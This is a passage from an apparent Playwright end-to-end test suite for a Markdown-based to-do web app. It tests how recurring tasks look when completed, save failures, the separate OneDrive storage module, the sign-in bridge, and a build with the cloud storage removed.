        i, c, now = page.evaluate("async () => { __tick('t-c'); let t; for (let n = 0; n < 200; n++){ await __wait(10); t = __todo.all().find(x => x.title === 'Report' && x.id !== 't-c'); if (t && __look(t.id)?.mark) break; } const r = [t.id, __look(t.id), __order()]; __tick(t.id); return r; }")
        check(f"{k} keep copies: the copy shows the checkmark and the new date, in the same place", i != "t-c" and c["mark"] and c["hi"] and c["date"].endswith("12/26") and now == was, (c, now)); page.wait_for_timeout(700)
        check(f"{k} …and a second click doesn't make a second copy", sum("title: Report" in x for n, x in fg.files().items() if n.endswith(".md")) == 2, list(fg.files()))
        ck("t-o").click(); page.wait_for_timeout(200); check(f"{k} a one-time task: as before, no such mark", page.evaluate(look, "t-o") is None)
        page.evaluate(slow); ck("t-w").click(); page.wait_for_timeout(200); page.screenshot(path=str(SHOTS / f"60-{'phone' if phone else 'pc'}-r412-done-shown.png")); page.wait_for_timeout(2200)
        check(f"{k} no page errors", not errors, errors[:3]); check(f"{k} never wrote without If-Match", not fg.violations, fg.violations[:3]); ctx.close()

        # the Today view: first the checkmark, then it leaves
        ctx, page, errors, fg = r3_open(browser, files, phone=phone, view="due"); page.wait_for_selector('.row[data-id="t-w"]'); page.evaluate("() => { " + page_js + " }")
        w = page.evaluate("async () => { __tick('t-w'); await __wait(60); return __look('t-w'); }")
        check(f"{k} Today: the task shows its checkmark and new date in the Today section first", w and w["sec"] == "tod" and w["mark"] and w["date"].endswith("12/26"), w)
        page.wait_for_timeout(900)
        check(f"{k} Today: …then it leaves the section, its subtask too", page.evaluate("() => ['t-w', 't-s'].filter(i => document.querySelector(`.row[data-sec=tod][data-id=\"${i}\"]`)).length") == 0)
        ctx.close()

    # not saved, slow, sort by Date, reduced motion
    ctx, page, errors, fg = r3_open(browser, files, **{"todo.sort|folder:": "date"}); was = page.evaluate(order); page.evaluate("() => { " + page_js + " }")
    page.evaluate("() => { const st = __todo.S.store, w = st.write; window.__w = 'fail'; st.write = async function(...a){ if (__w === 'fail') throw new __todo.OfflineError('x'); await new Promise(r => setTimeout(r, 1000)); return w.apply(this, a); }; }")
    page.locator('.row[data-id="t-w"] .ck').click(); page.wait_for_timeout(300); w = page.evaluate(look, "t-w")
    check("not saved: the mark goes at once, the old date is back", not w["mark"] and not w["hi"] and w["date"].endswith("12/25"), w)
    page.evaluate("() => { window.__w = 'slow'; }"); page.locator('.row[data-id="t-w"] .ck').click(); page.wait_for_timeout(1750); w = page.evaluate(look, "t-w")
    check("a slow connection: the mark stays until the task is saved (two files, 2 s), sorted by Date the row stays put", w["mark"] and page.evaluate(order) == was, (w, page.evaluate(order), was))
    page.wait_for_timeout(900); check("…then the row moves to its new date's place", not page.evaluate(look, "t-w")["mark"] and page.evaluate(order) != was, page.evaluate(order))
    page.emulate_media(reduced_motion="reduce"); w, name = page.evaluate("async () => { __tick('t-w'); await __wait(60); return [__look('t-w'), getComputedStyle(document.querySelector('.row[data-id=\"t-w\"] .row-date')).animationName]; }")
    check("reduced motion: no animation, the mark and the color stay", name == "none" and w["mark"] and w["color"] == "rgba(62, 207, 142, 0.28)", (name, w))
    ctx.close()


# ---------------------------------------------------------------- R4-2: each type of storage is a piece of its own
def test_r42_places(browser):
    print("\n[42] R4-2: OneDrive in its own module")
    F = r3_fm
    files = {"a.md": F("t-a", "Alpha", "due: 2026-12-25\n"), "b.md": F("t-b", "Beta", order=2)}
    copies = """async () => { const db = await new Promise(r => { const q = indexedDB.open('hta-device-copy'); q.onsuccess = () => r(q.result); });
      return new Promise(r => { const q = db.transaction('state').objectStore('state').getAllKeys(); q.onsuccess = () => r(q.result); }); }"""
    ready = "__todo.S.store && __todo.S.store.ready === true && !__todo.S.firstFill"
    settings = lambda page: (page.click("#app-menu"), page.locator("#pop button", has_text="Settings").click())

    # the labels of what a device keeps: if one of these changes, every device downloads everything again and loses its drafts
    ctx, page, errors, fg = r3_open(browser, files)
    fid = page.evaluate("JSON.parse(localStorage.getItem('todo.folderId'))")
    check("the remembered folder: same name and content as before", sorted(fid) == ["folder", "id", "user"] and fid["folder"] == FOLDER and fid["user"] == "test@example.com", fid)
    label = f"onedrive|test@example.com|id:{fid['id']}"
    check("the device copy and the drafts keep their label", page.evaluate(copies) == [label] and page.evaluate("__todo.S.draftScope") == label, page.evaluate(copies))
    page.evaluate("() => { __todo.S.place.signOut(); }"); page.wait_for_timeout(300)
    check("Sign out still removes this account's copy", page.evaluate(copies) == [])
    check("no page errors", not errors, errors[:3]); ctx.close()

    # Settings
    ctx, page, errors, fg = r3_open(browser, files); settings(page)
    check("Settings: the same three choices, in the same order", page.evaluate("() => [...document.querySelectorAll('#modal input[name=src]')].map(e => e.value)") == ["onedrive", "local", "demo"] and page.input_value("#m-folder") == FOLDER and "signed in as test@example.com" in page.inner_text("#modal"), page.inner_text("#modal"))
    page.click("#modal [data-a=ok]"); page.wait_for_timeout(300)
    check("Apply without a change: nothing reloads", page.evaluate("__todo.S.store.ready") and page.locator("#modal-bg.on").count() == 0)
    settings(page); page.check("#m-netlock"); page.click("#modal [data-a=ok]"); page.wait_for_timeout(200)
    check("the network lock asks for a storage that works without the internet", page.locator("#modal-bg.on").count() == 1 and "choose a local folder" in page.inner_text("#toast"), page.inner_text("#toast"))
    page.uncheck("#m-netlock"); page.fill("#m-folder", " /Other/Tasks/ ")
    page.evaluate("() => { window.__before = true; addEventListener('pagehide', () => sessionStorage.setItem('seen', localStorage.getItem('todo.folder'))); }"); page.click("#modal [data-a=ok]"); page.wait_for_function("!window.__before && window.__todo"); page.wait_for_timeout(300)
    check("another folder name: saved without the slashes, and the page reloads", page.evaluate("sessionStorage.getItem('seen')") == '"Other/Tasks"', page.evaluate("sessionStorage.getItem('seen')"))
    ctx.close()

    # two at once: nothing of one is shared with the other (Q2, B)
    ctx, page, errors, fg = r3_open(browser, files)
    two = page.evaluate("""() => { const other = __todo.oneDrivePlace(n => 'family.' + n), mine = __todo.S.place; localStorage.setItem('family.folder', '"Family"');
      return { mine: [mine.user(), mine.canSignIn(), mine.startText()], other: [other.user(), other.canSignIn(), other.startText()] }; }""")
    check("a second OneDrive place has its own sign-in and its own folder", two["mine"][:2] == ["test@example.com", True] and two["other"][:2] == ["", False] and "Family" in two["other"][2] and "Family" not in two["mine"][2], two)
    ctx.close()

    # the small sign-in window: Microsoft's answer in the address → only the bridge runs, not a second app
    import base64
    state = base64.urlsafe_b64encode(json.dumps({"id": "x", "meta": {"interactionType": "popup"}}).encode()).decode().rstrip("=")
    ctx, page, errors = new_page(browser); got = []
    page.on("response", lambda r: got.append((r.status, r.url.split("/app/")[-1].split("#")[0]))); page.goto(APP + "#code=abc&state=" + state); page.wait_for_timeout(500)
    check("the sign-in window loads only the bridge, from its new place", (200, "vendor/onedrive/msal-redirect-bridge.min.js") in got and page.evaluate("!!window.msalRedirectBridge && !window.__todo"), got)
    ctx.close()
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo"})); page.goto(APP); page.wait_for_selector(".row")
    check("the sign-in library loads from its new place", page.evaluate("typeof msal.PublicClientApplication") == "function"); ctx.close()

    # the same app without that folder (what "HTA No Cloud Service" will need, R4-10)
    sys.path.insert(0, str(ROOT / "tools"))
    import build
    bare = build.joined(without="storage/onedrive")
    check("left out of the build: nothing about it is in the page", not re.search(r"onedrive|microsoft|msal|graph\.", bare, re.I), re.findall(r".{30}(?:onedrive|microsoft|msal|graph\.).{30}", bare, re.I)[:3])
    ctx, page, errors = new_page(browser); asked = []
    page.on("request", lambda r: asked.append(r.url)); page.route(APP, lambda r: r.fulfill(body=bare, content_type="text/html; charset=utf-8")); page.goto(APP); page.wait_for_selector(".start")
    check("…it starts and offers a PC folder first", page.evaluate("() => [...document.querySelectorAll('.start button')].map(b => b.textContent)") == ["Open a local folder…", "Try the demo data", "Settings…"] and page.locator(".start h2").inner_text() == "Choose your task files", page.inner_text(".start"))
    page.evaluate("""async files => { const d = await (await navigator.storage.getDirectory()).getDirectoryHandle('bare', { create:true }); window.__d = d;
      for (const [n, s] of Object.entries(files)){ const w = await (await d.getFileHandle(n, { create:true })).createWritable(); await w.write(s); await w.close(); } await __todo.useStore(new __todo.FsStore(d)); }""", {**files, "_todo.json": '{"format": 6, "folders": []}\n'})
    page.wait_for_selector('.row[data-id="t-a"]'); page.locator('.row[data-id="t-a"] .ck').click(); page.wait_for_timeout(500)
    done = page.evaluate("async () => (await (await __d.getFileHandle('a.md')).getFile()).text()")
    check("…and works with one: a task is marked done in its file", "status: done" in done and page.get_attribute("#stat", "data-state") == "local", done)
    settings(page); check("…Settings offer only a PC folder and the demo", page.evaluate("() => [...document.querySelectorAll('#modal input[name=src]')].map(e => e.value)") == ["local", "demo"] and page.locator("#m-folder").count() == 0)
    page.click("#modal [data-a=cancel]"); page.locator('.row[data-id="t-b"] .row-more').click(); page.locator("#pop button", has_text="Delete").click(); page.wait_for_timeout(150)
    check("…messages fit too", "Recently deleted" in page.inner_text("#modal") and "recycle bin" not in page.inner_text("#modal").lower(), page.inner_text("#modal"))
    check("…no page errors, and every request stays on this address", not errors and all(u.startswith((APP, "blob:", "data:")) for u in asked), (errors[:3], [u for u in asked if not u.startswith(APP)][:3])); ctx.close()


def main():
    SHOTS.mkdir(parents=True, exist_ok=True)
    httpd = serve()
    only = set(sys.argv[1:])
    with sync_playwright() as p:
        launch = lambda: p.chromium.launch(**({"channel": os.environ["HTA_TEST_CHANNEL"]} if os.environ.get("HTA_TEST_CHANNEL") else {}))
        browser = launch()
        tests = [("build", test_build), ("store", test_store_suite), ("demo", test_phone_demo), ("onedrive", test_onedrive),
                 ("desktop", test_desktop_smoke), ("signedout", test_signed_out), ("resilience", test_resilience),
                 ("security", test_hostile_files), ("netlock", test_network_lock), ("phase4", test_phase4), ("desktopsite", test_desktop_site_phone), ("phase5", test_phase5), ("indent", test_indent_saveclose), ("pctoolbar", test_pc_toolbar), ("recurring", test_recurring), ("today", test_today), ("localfolder", test_local_folder), ("diag", test_diagnostics), ("devicecopy", test_device_copy), ("agentr1", test_agent_round1), ("agentr2", test_agent_round2), ("agentr3", test_agent_round3), ("r26", test_r26_signin_editor), ("r28p1", test_r28_phase1), ("r211", test_r211_fast_entry), ("fmtcheck", test_format_check), ("r25", test_r25_folders), ("r222", test_r222_reminders), ("r31", test_r31_rules), ("r3days", test_r3_days), ("r33", test_r33_picker), ("r34", test_r34_dates), ("r35", test_r35_status), ("r38", test_r38_folder_id), ("r39", test_r39_editor), ("r311", test_r311_gestures), ("tasklink", test_tasklink), ("r48", test_r48_done_elsewhere), ("r412", test_r412_done_shown), ("r42", test_r42_places), ("r226", test_r226_list_view), ("r235", test_r235_followups)]
        for name, fn in tests:
            if not only or name in only:
                try:
                    fn(browser)
                except Exception as e:  # keep going; report the crash as a failure
                    traceback.print_exc()
                    check(f"{name}: crashed", False, repr(e))
                if not browser.is_connected():  # the browser itself died (e.g. a Chromium CHECK): start a fresh one for the next group
                    print(f"  (browser crashed in group {name}; relaunching for the remaining groups)")
                    browser = launch()
        browser.close()
    httpd.shutdown()
    failed = [r for r in RESULTS if not r[1]]
    print(f"\n{len(RESULTS) - len(failed)} passed, {len(failed)} failed")
    sys.exit(1 if failed else 0)


if __name__ == "__main__":
    main()
